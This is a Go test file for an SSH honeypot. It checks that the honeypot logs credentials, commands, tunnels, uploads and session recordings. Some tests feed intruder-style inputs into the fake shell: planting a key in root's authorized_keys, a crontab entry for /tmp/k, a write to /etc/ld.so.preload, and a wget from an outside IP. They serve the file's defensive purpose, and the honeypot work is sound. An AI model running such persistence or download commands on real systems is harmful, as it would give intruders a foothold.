package ssh

import (
	"bytes"
	"context"
	"crypto/ed25519"
	"crypto/tls"
	"encoding/binary"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net"
	"net/netip"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	gossh "golang.org/x/crypto/ssh"

	"github.com/the-it-dept/honeypot/internal/access"
	_ "github.com/the-it-dept/honeypot/internal/cmds/sys" // for the commands that show the machine
	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/names"
	"github.com/the-it-dept/honeypot/internal/quarantine"
	"github.com/the-it-dept/honeypot/internal/record"
	"github.com/the-it-dept/honeypot/internal/svc"
	"github.com/the-it-dept/honeypot/internal/testkit"
	"github.com/the-it-dept/honeypot/internal/testkit/raced"
	"github.com/the-it-dept/honeypot/internal/world"
)

// serve starts the service and returns the client's end of a connection to it.
func serve(t *testing.T, d svc.Deps, opts map[string]string) (net.Conn, *event.Memory, func()) {
	t.Helper()
	d.Options = opts
	s, err := New(d)
	if err != nil {
		t.Fatal(err)
	}
	c, log, wait := svc.ServeTest(s.(svc.Service), "ssh")
	_ = c.SetDeadline(time.Now().Add(20 * time.Second))
	return c, log, func() { _ = c.Close(); wait() }
}

func deps(t *testing.T) svc.Deps {
	t.Helper()
	d, _, stop := testkit.Deps()
	t.Cleanup(stop)
	return d
}

func dial(t *testing.T, c net.Conn, user string, auth ...gossh.AuthMethod) *gossh.Client {
	t.Helper()
	cl, err := clientLogin(c, user, auth...)
	if err != nil {
		t.Fatal(err)
	}
	return cl
}

func clientLogin(c net.Conn, user string, auth ...gossh.AuthMethod) (*gossh.Client, error) {
	if auth == nil {
		auth = []gossh.AuthMethod{gossh.Password("hunter2")}
	}
	cc, ch, rq, err := gossh.NewClientConn(c, "honeypot", &gossh.ClientConfig{User: user, Auth: auth, HostKeyCallback: gossh.InsecureIgnoreHostKey()}) //nolint:gosec // a test
	if err != nil {
		return nil, err
	}
	return gossh.NewClient(cc, ch, rq), nil
}

func run(t *testing.T, cl *gossh.Client, cmd, stdin string) (string, string, error) {
	t.Helper()
	s, err := cl.NewSession()
	if err != nil {
		t.Fatal(err)
	}
	defer s.Close()
	var out, errb bytes.Buffer
	s.Stdout, s.Stderr = &out, &errb
	if stdin != "" {
		s.Stdin = strings.NewReader(stdin)
	}
	err = s.Run(cmd)
	return out.String(), errb.String(), err
}

// TestProxied goes through a tunnel to the outside world, where somebody seems to be and nobody is.
func TestProxied(t *testing.T) {
	d := deps(t)
	seen := &event.Memory{}
	d.Bus = event.NewBus("test", seen)
	d.Quarantine = &quarantine.Store{Dir: t.TempDir()}
	c, end := join(t, d)
	cl := dial(t, c, "root")
	open := func(target string) net.Conn {
		t.Helper()
		n, err := cl.Dial("tcp", target)
		if err != nil {
			t.Fatalf("%s: %v", target, err)
		}
		return n
	}
	ask := func(n net.Conn, say, want string) {
		t.Helper()
		_, _ = io.WriteString(n, say)
		b := make([]byte, len(want))
		if _, _ = io.ReadFull(n, b); string(b) != want {
			t.Errorf("%q: %q", say, b)
		}
		_ = n.Close()
	}
	ask(open("192.0.2.7:8081"), "GET / HTTP/1.1\r\nHost: 192.0.2.7\r\nConnection: close\r\n\r\n", "HTTP/1.1 200 OK\r\n")
	tc := tls.Client(open("shop.example.com:8443"), &tls.Config{ServerName: "shop.example.com", InsecureSkipVerify: true}) //nolint:gosec // a test
	ask(tc, "GET / HTTP/1.1\r\nHost: shop.example.com\r\nConnection: close\r\n\r\n", "HTTP/1.1 200 OK\r\n")
	for port, say := range map[string]string{"2535": "open sesame", "2536": strings.Repeat("x", 100<<10)} { // nobody knows what this is
		n := open("192.0.2.1:" + port)
		_, _ = io.WriteString(n, say)
		if err := n.(interface{ CloseWrite() error }).CloseWrite(); err != nil {
			t.Error(err)
		}
		if b, _ := io.ReadAll(n); len(b) > 0 {
			t.Errorf("%q", b)
		}
	}
	start := time.Now()
	_ = open("8.8.8.8:53").Close() // which the shell's programs reach too
	if took := time.Since(start); took < names.Trip(d.Machine.Seed, "8.8.8.8") {
		t.Errorf("8.8.8.8 is %v away", took)
	}
	for _, target := range []string{"224.0.0.1:80", "255.255.255.255:80", "192.0.2.1:0"} { // as from any program
		short := names.SynAfter
		names.SynAfter = 10 * time.Millisecond
		if _, err := cl.Dial("tcp", target); err == nil {
			t.Errorf("%s answers", target)
		}
		names.SynAfter = short
	}
	_ = cl.Close()
	end()
	d.Bus.Close()
	for _, target := range []string{"192.0.2.7:8081", "shop.example.com:8443", "192.0.2.1:2535"} {
		if !has(seen.Events(event.Forward), func(e event.Event) bool { return e.Data["target"] == target && e.Data["played"] == true }) {
			t.Errorf("nothing about %s in %+v", target, seen.Events(event.Forward))
		}
	}
	if !has(seen.Events(event.HTTPRequest), func(e event.Event) bool { return e.Host == "shop.example.com" }) {
		t.Error("what was asked through TLS is not recorded")
	}
	sent := seen.Events(event.Payload)
	if !has(sent, func(e event.Event) bool { return e.Data["raw"] == "open sesame" && e.DstPort == 2535 }) {
		t.Errorf("%+v", sent)
	}
	if !has(sent, func(e event.Event) bool { return e.SHA256 != "" && e.Size == 64<<10 && e.Data["more"] == int64(36<<10) }) {
		t.Errorf("%+v", sent)
	}
}

func has(l []event.Event, f func(event.Event) bool) bool { return slices.ContainsFunc(l, f) }

func TestAnyCredentialGetsIn(t *testing.T) {
	_, priv, _ := ed25519.GenerateKey(nil)
	signer, _ := gossh.NewSignerFromKey(priv)
	for name, auth := range map[string]gossh.AuthMethod{
		"password": gossh.Password("p\xffw"),
		"key":      gossh.PublicKeys(signer),
		"keyboard-interactive": gossh.KeyboardInteractive(func(_, _ string, q []string, _ []bool) ([]string, error) {
			return slices.Repeat([]string{"typed"}, len(q)), nil
		}),
	} {
		t.Run(name, func(t *testing.T) {
			c, log, done := serve(t, deps(t), map[string]string{"keyboard": "true"})
			cl := dial(t, c, "nobody-here", auth)
			out, _, err := run(t, cl, "echo $USER", "")
			if err != nil || out != "nobody-here\n" {
				t.Errorf("%q, %v", out, err)
			}
			done()
			l := log.Events(event.Login)
			if len(l) != 1 || l[0].Data["accepted"] != true || l[0].User != "nobody-here" || !strings.HasPrefix(l[0].Client, "SSH-2.0-Go") || len(l[0].Data["hassh"].(string)) != 32 {
				t.Fatalf("%+v", l)
			}
			switch name {
			case "key":
				if l[0].Key != gossh.FingerprintSHA256(signer.PublicKey()) || l[0].Data["authorized_key"] != strings.TrimSpace(string(gossh.MarshalAuthorizedKey(signer.PublicKey()))) {
					t.Errorf("%+v", l[0])
				}
			case "keyboard-interactive":
				if l[0].Password != "typed" {
					t.Errorf("%+v", l[0])
				}
			}
			if k := log.Events(Kex); len(k) != 1 || !strings.Contains(k[0].Data["kex"].(string), "curve25519-sha256") {
				t.Errorf("%+v", k)
			}
		})
	}
}

func TestRejectFirst(t *testing.T) {
	d := deps(t)
	d.Access = access.New(access.Options{RejectFirst: 1})
	c, log, done := serve(t, d, nil)
	n := 0
	start := time.Now()
	dial(t, c, "root", gossh.RetryableAuthMethod(gossh.PasswordCallback(func() (string, error) { n++; return fmt.Sprint("try", n), nil }), 3))
	if n != 2 || time.Since(start) < 1500*time.Millisecond {
		t.Errorf("%d tries in %v", n, time.Since(start))
	}
	done()
	if l := log.Events(event.Login); len(l) != 2 || l[0].Data["accepted"] != false || l[1].Data["accepted"] != true || l[1].Password != "try2" {
		t.Errorf("%+v", l)
	}
}

// The first password is the right one from then on, for this source, and passwd changes it. A key is judged by itself.
func TestTheFirstPasswordStays(t *testing.T) {
	d := deps(t)
	try := func(want bool, a gossh.AuthMethod) *gossh.Client {
		t.Helper()
		c, _, _ := serve(t, d, nil)
		cl, err := clientLogin(c, "root", a)
		if want != (err == nil) {
			t.Fatalf("got in: %v, want %v", err, want)
		}
		return cl
	}
	signer := func() gossh.AuthMethod {
		_, k, _ := ed25519.GenerateKey(nil)
		s, _ := gossh.NewSignerFromKey(k)
		return gossh.PublicKeys(s)
	}
	cl := try(true, gossh.Password("hunter2"))
	try(false, gossh.Password("letmein"))
	try(true, gossh.Password("hunter2"))
	if _, e, err := run(t, cl, "echo root:better | chpasswd", ""); err != nil {
		t.Fatal(e, err)
	}
	try(false, gossh.Password("hunter2"))
	try(true, gossh.Password("better"))

	_, k, _ := ed25519.GenerateKey(nil)
	planted, _ := gossh.NewSignerFromKey(k)
	line := string(gossh.MarshalAuthorizedKey(planted.PublicKey()))
	if _, e, err := run(t, cl, "cat > /root/.ssh/authorized_keys", line); err != nil {
		t.Fatal(e, err)
	}
	try(false, signer()) // a key nobody has put there
	try(true, gossh.PublicKeys(planted))
}

func TestOptions(t *testing.T) {
	d := deps(t)
	for _, o := range []map[string]string{{"persona": "mac"}, {"keyboard": "perhaps"}, {"colour": "red"}} {
		d.Options = o
		if _, err := New(d); err == nil {
			t.Errorf("%v was taken", o)
		}
	}
}

func TestExec(t *testing.T) {
	c, log, done := serve(t, deps(t), nil)
	cl := dial(t, c, "root")
	if string(cl.ServerVersion()) != "SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.20" {
		t.Errorf("%s", cl.ServerVersion())
	}
	out, errs, err := run(t, cl, "echo out; echo err >&2; exit 3", "")
	if e := (*gossh.ExitError)(nil); !asExit(err, &e) || e.ExitStatus() != 3 || out != "out\n" || errs != "err\n" {
		t.Errorf("%q %q %v", out, errs, err)
	}
	if out, _, err := run(t, cl, "cat > /tmp/x; wc -c < /tmp/x; echo $SSH_CONNECTION", "hello"); err != nil || !strings.HasPrefix(out, "5\n127.0.0.1 ") {
		t.Errorf("%q %v", out, err)
	}
	done()
	if !has(log.Events(event.Command), func(e event.Event) bool { return strings.HasPrefix(e.Command, "echo out") && e.Data["status"] == 3 }) {
		t.Errorf("%+v", log.Events(event.Command))
	}
	if !has(log.Events(event.FileUpload), func(e event.Event) bool { return e.File == "/tmp/x" && e.Size == 5 }) {
		t.Errorf("the file it wrote was not kept: %+v", log.Events(event.FileUpload))
	}
}

// What a command without a terminal printed is kept, to a limit. One that printed nothing has nothing to keep.
func TestExecIsRecorded(t *testing.T) {
	d := deps(t)
	rec := &record.Dir{Path: t.TempDir()}
	d.Recorder = rec
	c, log, done := serve(t, d, nil)
	cl := dial(t, c, "root")
	run(t, cl, "true", "")
	run(t, cl, "echo one; echo two >&2", "")
	if out, _, _ := run(t, cl, "head -c 200000 /dev/zero | tr '\\0' x; echo end", ""); len(out) != 200004 {
		t.Errorf("the client was given %d bytes", len(out))
	}
	_ = cl.Close()
	done()
	ids := rec.Of(log.Events()[0].Session)
	if len(ids) != 2 {
		t.Fatalf("recordings %v", ids)
	}
	film := func(id string) string {
		b, err := os.ReadFile(filepath.Join(rec.Path, id+".cast"))
		if err != nil {
			t.Fatal(err)
		}
		var all strings.Builder
		for _, l := range strings.Split(string(b), "\n")[1:] {
			var e []any
			if json.Unmarshal([]byte(l), &e) == nil && e[1] == "o" {
				all.WriteString(e[2].(string))
			}
		}
		return all.String()
	}
	if got := film(ids[0]); got != "$ echo one; echo two >&2\r\none\r\ntwo\r\n" {
		t.Errorf("%q", got)
	}
	if got := film(ids[1]); strings.Count(got, "x") != 64<<10+1 || !strings.HasSuffix(got, "\r\n[the rest was not recorded]\r\n") {
		t.Errorf("%d bytes, ending %q", len(got), got[max(len(got)-60, 0):])
	}
	if has(log.Events(), func(e event.Event) bool { return e.Data["tty"] == true }) {
		t.Error("a command without a terminal is said to have one")
	}
}

func asExit(err error, to **gossh.ExitError) bool { return errors.As(err, to) }

func TestTerminal(t *testing.T) {
	d := deps(t)
	rec := &record.Dir{Path: t.TempDir()}
	d.Recorder = rec
	c, log, done := serve(t, d, nil)
	cl := dial(t, c, "root")
	s, err := cl.NewSession()
	if err != nil {
		t.Fatal(err)
	}
	if err := s.Setenv("LC_ALL", "C"); err != nil {
		t.Errorf("LC_ALL: %v", err)
	}
	if s.Setenv("LD_PRELOAD", "x") == nil {
		t.Error("sshd refuses this variable")
	}
	in, _ := s.StdinPipe()
	out, _ := s.StdoutPipe()
	if err := s.RequestPty("vt100", 30, 100, nil); err != nil {
		t.Fatal(err)
	}
	if err := s.Shell(); err != nil {
		t.Fatal(err)
	}
	prompt := "root@" + d.Machine.Hostname + ":~# "
	if got := until(t, out, prompt); !strings.Contains(got, "Last login") {
		t.Errorf("%q", got)
	}
	_ = s.WindowChange(40, 132)
	_, _ = io.WriteString(in, "echo $TERM $LC_ALL $SSH_TTY\r")
	if got := until(t, out, prompt); !strings.Contains(got, "vt100 C /dev/pts/0\r\n") {
		t.Errorf("%q", got)
	}
	_, _ = io.WriteString(in, "exit 4\r")
	if e := (*gossh.ExitError)(nil); !asExit(s.Wait(), &e) || e.ExitStatus() != 4 {
		t.Errorf("%v", e)
	}
	done()
	if l := log.Events(event.Command); len(l) != 2 || l[0].Data["tty"] != true || len(log.Events(Env)) != 2 {
		t.Errorf("%+v", log.Events(event.Command))
	}
	l, _ := rec.List()
	if len(l) != 1 || l[0].ID != log.Events()[0].Session || l[0].Size < 200 {
		t.Errorf("%+v", l)
	}
}

func until(t *testing.T, r io.Reader, want string) string {
	t.Helper()
	var got []byte
	b := make([]byte, 4096)
	for !strings.Contains(string(got), want) {
		n, err := r.Read(b)
		got = append(got, b[:n]...)
		if err != nil {
			t.Fatalf("%v before %q: %q", err, want, got)
		}
	}
	return string(got)
}

func TestSignal(t *testing.T) {
	c, _, done := serve(t, deps(t), nil)
	defer done()
	s, err := dial(t, c, "ubuntu").NewSession() // sshd passes none on to root's programs
	if err != nil {
		t.Fatal(err)
	}
	if err := s.Start("sleep 100"); err != nil {
		t.Fatal(err)
	}
	_ = s.Signal(gossh.SIGTERM)
	if e := (*gossh.ExitError)(nil); !asExit(s.Wait(), &e) || e.Signal() != "TERM" {
		t.Errorf("%+v", e)
	}
}

func TestSessionLimit(t *testing.T) {
	c, _, done := serve(t, deps(t), nil)
	defer done()
	cl := dial(t, c, "root")
	for i := range 11 {
		s, err := cl.NewSession()
		if i < 10 && err != nil || i == 10 && err == nil {
			t.Errorf("session %d: %v", i, err)
		}
		if s != nil {
			defer s.Close()
		}
	}
}

func TestHostKeyProof(t *testing.T) {
	c, _, done := serve(t, deps(t), nil)
	defer done()
	cc, _, reqs, err := gossh.NewClientConn(c, "x", &gossh.ClientConfig{User: "root", Auth: []gossh.AuthMethod{gossh.Password("x")}, HostKeyCallback: gossh.InsecureIgnoreHostKey()}) //nolint:gosec // a test
	if err != nil {
		t.Fatal(err)
	}
	r := <-reqs
	if r.Type != "hostkeys-00@openssh.com" {
		t.Fatal(r.Type)
	}
	ok, sigs, err := cc.SendRequest("hostkeys-prove-00@openssh.com", true, r.Payload)
	if !ok || err != nil {
		t.Fatal(ok, err)
	}
	n := 0
	for keys := r.Payload; len(keys) > 0; n++ {
		var blob, sig []byte
		blob, keys, _ = takeString(keys)
		sig, sigs, _ = takeString(sigs)
		k, err := gossh.ParsePublicKey(blob)
		if err != nil {
			t.Fatal(err)
		}
		var s gossh.Signature
		if err := gossh.Unmarshal(sig, &s); err != nil {
			t.Fatal(err)
		}
		data := appendString(appendString(appendString(nil, "hostkeys-prove-00@openssh.com"), cc.SessionID()), blob)
		if err := k.Verify(data, &s); err != nil {
			t.Errorf("%s: %v", k.Type(), err)
		}
	}
	if n != 3 {
		t.Errorf("%d keys", n)
	}
	if ok, sigs, _ := cc.SendRequest("hostkeys-prove-00@openssh.com", true, nil); !ok || len(sigs) > 0 { // as OpenSSH has it
		t.Errorf("no keys: %v %x", ok, sigs)
	}
	for _, bad := range [][]byte{{0, 0, 0, 9}, appendString(nil, "x")} {
		if ok, _, _ := cc.SendRequest("hostkeys-prove-00@openssh.com", true, bad); ok {
			t.Errorf("%x was signed", bad)
		}
	}
}

// TestTunnels follows tunnels to where they lead: a service of this machine, by any of its names, or nowhere.
func TestTunnels(t *testing.T) {
	d := deps(t)
	seen := &event.Memory{}
	d.Bus = event.NewBus("test", seen)
	c, end := join(t, d)
	cl := dial(t, c, "root")

	through := func(target, say string) string {
		t.Helper()
		n, err := cl.Dial("tcp", target)
		if err != nil {
			return err.Error()
		}
		defer n.Close()
		_, _ = io.WriteString(n, say)
		b, _ := io.ReadAll(n)
		return string(b)
	}
	for _, host := range []string{"127.0.0.1", "localhost", d.Machine.Hostname, d.Machine.PrivateIP.String(), "127.0.0.53"} {
		if got := through(host+":22", "hello\r\n"); got != "SSH-2.0-"+world.OpenSSH(d.Machine)+"\r\nInvalid SSH identification string.\r\n" {
			t.Errorf("%s: %q", host, got)
		}
	}
	const refused, lost, unknown = "ssh: rejected: connect failed (\"Connection refused\")", "ssh: rejected: connect failed (\"No route to host\")", "ssh: rejected: connect failed (\"Name or service not known\")"
	for target, want := range map[string]string{"127.0.0.1:9": refused, "localhost:9": refused, d.Machine.PrivateIP.String() + ":9": refused, "192.168.77.1:25": lost, "nosuch.invalid:80": unknown} {
		start := time.Now()
		if got := through(target, "EHLO x\r\n"); got != want {
			t.Errorf("%s: %q", target, got)
		}
		if took := time.Since(start); want == refused && took > raced.Limit(time.Second) || want == lost && took < 2*time.Second {
			t.Errorf("%s took %v", target, took)
		}
	}
	if ch, _, err := cl.OpenChannel("direct-streamlocal@openssh.com", append(appendString(nil, "/var/run/none.sock"), 0, 0, 0, 0, 0, 0, 0, 0)); err == nil {
		_ = ch.Close()
		t.Error("a socket that there is not opened")
	}
	listen := func(name, host string, port uint32) (bool, []byte) {
		t.Helper()
		ok, reply, err := cl.SendRequest(name, true, gossh.Marshal(struct {
			H string
			P uint32
		}{host, port}))
		if err != nil {
			t.Error(err)
		}
		return ok, reply
	}
	if ok, reply := listen("tcpip-forward", "0.0.0.0", 0); !ok || len(reply) != 4 || binary.BigEndian.Uint32(reply) < 1024 {
		t.Errorf("%v %x", ok, reply)
	} else if ok, _ = listen("cancel-tcpip-forward", "0.0.0.0", binary.BigEndian.Uint32(reply)); !ok {
		t.Error("it is not listening")
	}
	if ok, _ := listen("tcpip-forward", "localhost", 4000); !ok {
		t.Error("a free port was not given")
	}
	if ok, _ := listen("tcpip-forward", "127.0.0.1", 4000); ok {
		t.Error("a port was given twice")
	}
	if out, _, _ := run(t, cl, "ss -Hltnp 'sport = :4000'; curl -sS -m 5 http://127.0.0.1:4000/ 2>&1", ""); !strings.Contains(out, " 127.0.0.1:4000 ") || !strings.Contains(out, `"sshd"`) || !strings.HasSuffix(out, "\ncurl: (52) Empty reply from server\n") {
		t.Errorf("the end of a tunnel is not there: %q", out)
	}
	if ok, _ := listen("tcpip-forward", "localhost", 4001); !ok {
		t.Error("no second port")
	}
	if out, _, _ := run(t, cl, "ss -Hltnp | grep -oE ':400[01] .*fd=[0-9]+' | grep -o 'fd=.*' | sort", ""); out != "fd=10\nfd=9\n" {
		t.Errorf("two sockets of one process: %q", out)
	}
	if ok, _ := listen("cancel-tcpip-forward", "localhost", 4000); !ok {
		t.Error("it is not listening")
	}
	if out, _, _ := run(t, cl, "ss -Hltn 'sport = :4000'; nc -l -p 4000 < /dev/null > /dev/null 2>&1 & sleep 0.3; ss -Hltn 'sport = :4000' | wc -l", ""); out != "1\n" {
		t.Errorf("after the end of the tunnel: %q", out)
	} else if ok, _ := listen("tcpip-forward", "localhost", 4000); ok {
		t.Error("the port of a program was given")
	}
	short := names.SynAfter
	names.SynAfter = 2 * time.Minute
	defer func() { names.SynAfter = short }()
	go func() { _, _ = cl.Dial("tcp", "224.0.0.1:25") }()
	time.Sleep(200 * time.Millisecond)
	_ = cl.Close()
	end()
	d.Bus.Close()
	forwards := seen.Events(event.Forward)
	for target, want := range map[string]string{"127.0.0.1:22": "connected", "localhost:22": "connected", "127.0.0.1:9": "connection refused", "192.168.77.1:25": "no route to host", "224.0.0.1:25": "the client left",
		"nosuch.invalid:80": "name or service not known", "/var/run/none.sock": "connection refused"} {
		if !has(forwards, func(e event.Event) bool {
			return e.Data["target"] == target && e.Data["outcome"] == want && (want != "connected" || e.Data["raw"] == `hello\r\n`)
		}) {
			t.Errorf("nothing about %s being %s in %+v", target, want, forwards)
		}
	}
	mine := seen.Events(event.Login)[0].Session
	if !has(seen.Events(event.ConnOpen), func(e event.Event) bool { return e.Data["from_session"] == mine }) {
		t.Errorf("no conversation says that it came through a tunnel: %+v", seen.Events(event.ConnOpen))
	}
}

// join is serve on the bus of d, where what else is served there can be found.
func join(t *testing.T, d svc.Deps) (net.Conn, func()) {
	t.Helper()
	s, err := New(d)
	if err != nil {
		t.Fatal(err)
	}
	l, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer l.Close()
	c, err := net.Dial("tcp", l.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	there, err := l.Accept()
	if err != nil {
		t.Fatal(err)
	}
	_ = c.SetDeadline(time.Now().Add(20 * time.Second))
	sess := svc.NewSession(d.Bus, "ssh", netip.MustParseAddrPort("198.51.100.7:40000"), 22)
	done := make(chan struct{})
	go func() {
		defer close(done)
		defer there.Close()
		s.(svc.Service).Serve(context.Background(), svc.NewConn(there, sess, svc.DefaultLimits))
	}()
	return c, func() { _ = c.Close(); <-done; sess.End() }
}

// TestEveryGuessIsRecorded has clients that try several credentials on one connection, as guessers do: paramiko asks for
// the service again before each.
func TestEveryGuessIsRecorded(t *testing.T) {
	d := deps(t)
	d.Access.Set(netip.MustParseAddr("127.0.0.1"), "root", "the right one")
	d.Access.AddKey(netip.MustParseAddr("127.0.0.1"), "root", gossh.FingerprintSHA256(oddKey(0).PublicKey()))
	c, log, done := serve(t, d, nil)
	defer c.Close()
	o := newOdd(t, c)
	o.exchange("")
	service := msg(5, str("ssh-userauth"))
	want := map[string]bool{}
	for i, p := range []string{"b1", "", strings.Repeat("long", 500), "b2"} {
		want[p] = true
		o.send(service)
		o.want(6)
		if i == 1 {
			o.send(request("root", "ssh-connection", "keyboard-interactive", str("", "")))
			if m := o.want(51); !bytes.Contains(m, []byte("publickey,password\x00")) {
				t.Errorf("%q", m)
			}
		}
		o.send(passwordOf("root", p))
		o.want(51)
	}
	want["old"], want["b3\x00"] = true, true
	change := request("root", "ssh-connection", "password", []byte{1}, str("old", "new"))
	c2, log2, end2 := serve(t, d, nil)
	defer c2.Close()
	o2 := newOdd(t, c2)
	o2.exchange("").service()
	o2.send(change)
	o2.want(51)
	o2.send(ask("root", oddKey(1)))
	o2.want(51)
	o2.send(passwordOf("root", "b3\x00"))
	if p, ok := o2.next(5 * time.Second); !ok || p != nil {
		t.Errorf("a password that sshd cannot read was answered with %q", p)
	}
	done()
	end2()
	l := append(log.Events(event.Login), log2.Events(event.Login)...)
	key := false
	for _, e := range l {
		if e.Data["accepted"] == true {
			t.Errorf("%+v", e)
		}
		if key = key || e.Key == gossh.FingerprintSHA256(oddKey(1).PublicKey()); e.Key == "" {
			delete(want, e.Password)
		}
		if e.Password == "old" && e.Data["new_password"] != "new" {
			t.Errorf("%+v", e)
		}
	}
	if len(want) > 0 || !key {
		t.Errorf("not in the log: %v (the key: %v)", want, key)
	}
}

func TestNotSSH(t *testing.T) {
	c, log, done := serve(t, deps(t), nil)
	_, _ = io.WriteString(c, "GET / HTTP/1.1\r\nHost: x\r\n\r\n")
	b, _ := io.ReadAll(c)
	if !strings.HasPrefix(string(b), "SSH-2.0-OpenSSH_9.6p1") {
		t.Errorf("%q", b)
	}
	done()
	if l := log.Events(event.Payload); len(l) != 1 || !strings.HasPrefix(l[0].Data["raw"].(string), "GET / HTTP/1.1") {
		t.Errorf("%+v", l)
	}
}

func TestWindowsUsers(t *testing.T) {
	for name, want := range map[string]bool{"administrator": true, "Administrator": true, "admin.win": true, `CORP\bob`: true, "admin": false, "root": false, "": false} {
		if windowsUser(name) != want {
			t.Errorf("%q: %v", name, !want)
		}
	}
	d := deps(t)
	c, log, done := serve(t, d, nil)
	cl := dial(t, c, "Administrator")
	_, _, _ = run(t, cl, "ver", "")
	done()
	if l := log.Events(event.ConnClose); len(l) != 1 || l[0].Persona != "windows" {
		t.Errorf("%+v", l)
	}
	d.Options = map[string]string{"persona": "windows"}
	s, _ := New(d)
	if v := s.(*service).version; v != "SSH-2.0-OpenSSH_for_Windows_9.5" {
		t.Error(v)
	}
}

// A client that types ahead and leaves is still heard.
func TestTypeAheadAndLeave(t *testing.T) {
	c, log, done := serve(t, deps(t), nil)
	cl := dial(t, c, "root")
	s, _ := cl.NewSession()
	in, _ := s.StdinPipe()
	if err := s.Shell(); err != nil {
		t.Fatal(err)
	}
	_, _ = io.WriteString(in, "sleep 0.3\necho two > /tmp/two\n") // the second is read when the client has long gone
	done()
	if l := log.Events(event.Command); len(l) != 2 {
		t.Errorf("%+v", l)
	}
}

// The key files, the version of the package and that of the client are the first things compared with the banner.
func TestFilesAgreeWithTheServer(t *testing.T) {
	d := deps(t)
	fsys := d.Homes.For("x").As(0, 0)
	for _, algo := range []string{gossh.KeyAlgoED25519, gossh.KeyAlgoECDSA256, gossh.KeyAlgoRSASHA256} {
		c, _, done := serve(t, d, nil)
		var live gossh.PublicKey
		cc, ch, rq, err := gossh.NewClientConn(c, "honeypot", &gossh.ClientConfig{User: "root", Auth: []gossh.AuthMethod{gossh.Password("x")}, HostKeyAlgorithms: []string{algo},
			HostKeyCallback: func(_ string, _ net.Addr, k gossh.PublicKey) error { live = k; return nil }})
		if err != nil {
			t.Fatal(err)
		}
		cl := gossh.NewClient(cc, ch, rq)
		kind := map[string]string{gossh.KeyAlgoED25519: "ed25519", gossh.KeyAlgoECDSA256: "ecdsa", gossh.KeyAlgoRSASHA256: "rsa"}[algo]
		b, err := fsys.ReadFile("/etc/ssh/ssh_host_" + kind + "_key.pub")
		if err != nil {
			t.Fatal(err)
		}
		if pub, _, _, _, err := gossh.ParseAuthorizedKey(b); err != nil || !bytes.Equal(pub.Marshal(), live.Marshal()) {
			t.Errorf("%s: the server has another key than the file: %v", kind, err)
		}
		if p, err := fsys.ReadFile("/etc/ssh/ssh_host_" + kind + "_key"); err != nil || !bytes.HasPrefix(p, []byte("-----BEGIN OPENSSH PRIVATE KEY-----\n")) {
			t.Errorf("%s: no private half: %v", kind, err)
		}
		if kind == "rsa" {
			version := strings.TrimPrefix(string(cc.ServerVersion()), "SSH-2.0-") // OpenSSH_9.6p1 Ubuntu-3ubuntu13.20
			if _, e, _ := run(t, cl, "ssh -V", ""); !strings.HasPrefix(e, version+", OpenSSL") {
				t.Errorf("ssh -V says %q, the banner %q", e, version)
			}
			want := strings.Replace(strings.TrimPrefix(version, "OpenSSH_"), " Ubuntu-", "-", 1)
			if o, _, _ := run(t, cl, "dpkg-query -W openssh-server", ""); o != "openssh-server\t1:"+want+"\n" {
				t.Errorf("dpkg says %q, the banner %q", o, version)
			}
		}
		done()
	}
}

// TestWhatIsLeftGoesOn: a loader hangs up at once, and its later stages are what is worth seeing.
func TestWhatIsLeftGoesOn(t *testing.T) {
	c, log, done := serve(t, deps(t), nil)
	cl := dial(t, c, "root")
	one, err := cl.NewSession()
	if err != nil {
		t.Fatal(err)
	}
	if err := one.Start("sleep 4; echo '* * * * * /tmp/k' | crontab -"); err != nil {
		t.Fatal(err)
	}
	two, err := cl.NewSession()
	if err != nil {
		t.Fatal(err)
	}
	in, _ := two.StdinPipe()
	if err := two.RequestPty("xterm", 24, 80, nil); err != nil {
		t.Fatal(err)
	}
	if err := two.Shell(); err != nil {
		t.Fatal(err)
	}
	_, _ = io.WriteString(in, "sleep 4\necho x > /etc/ld.so.preload\nexit\nwget http://203.0.113.9/late\n")
	time.Sleep(300 * time.Millisecond)
	_ = c.Close()
	var ids []string
	for end := time.Now().Add(raced.Limit(15 * time.Second)); time.Now().Before(end); time.Sleep(20 * time.Millisecond) {
		ids = nil
		for _, e := range append(append(log.Events("persistence.file"), log.Events("persistence.cron")...), log.Events(event.Command)...) {
			if e.Kind != event.Command || e.Data["ran"] == false {
				ids = append(ids, e.Session)
			}
		}
		if len(ids) >= 3 {
			break
		}
	}
	done()
	if len(ids) != 3 || ids[0] != ids[1] || ids[0] != ids[2] || ids[0] != log.Events(event.Login)[0].Session {
		t.Errorf("recorded in the sessions %q", ids)
	}
}
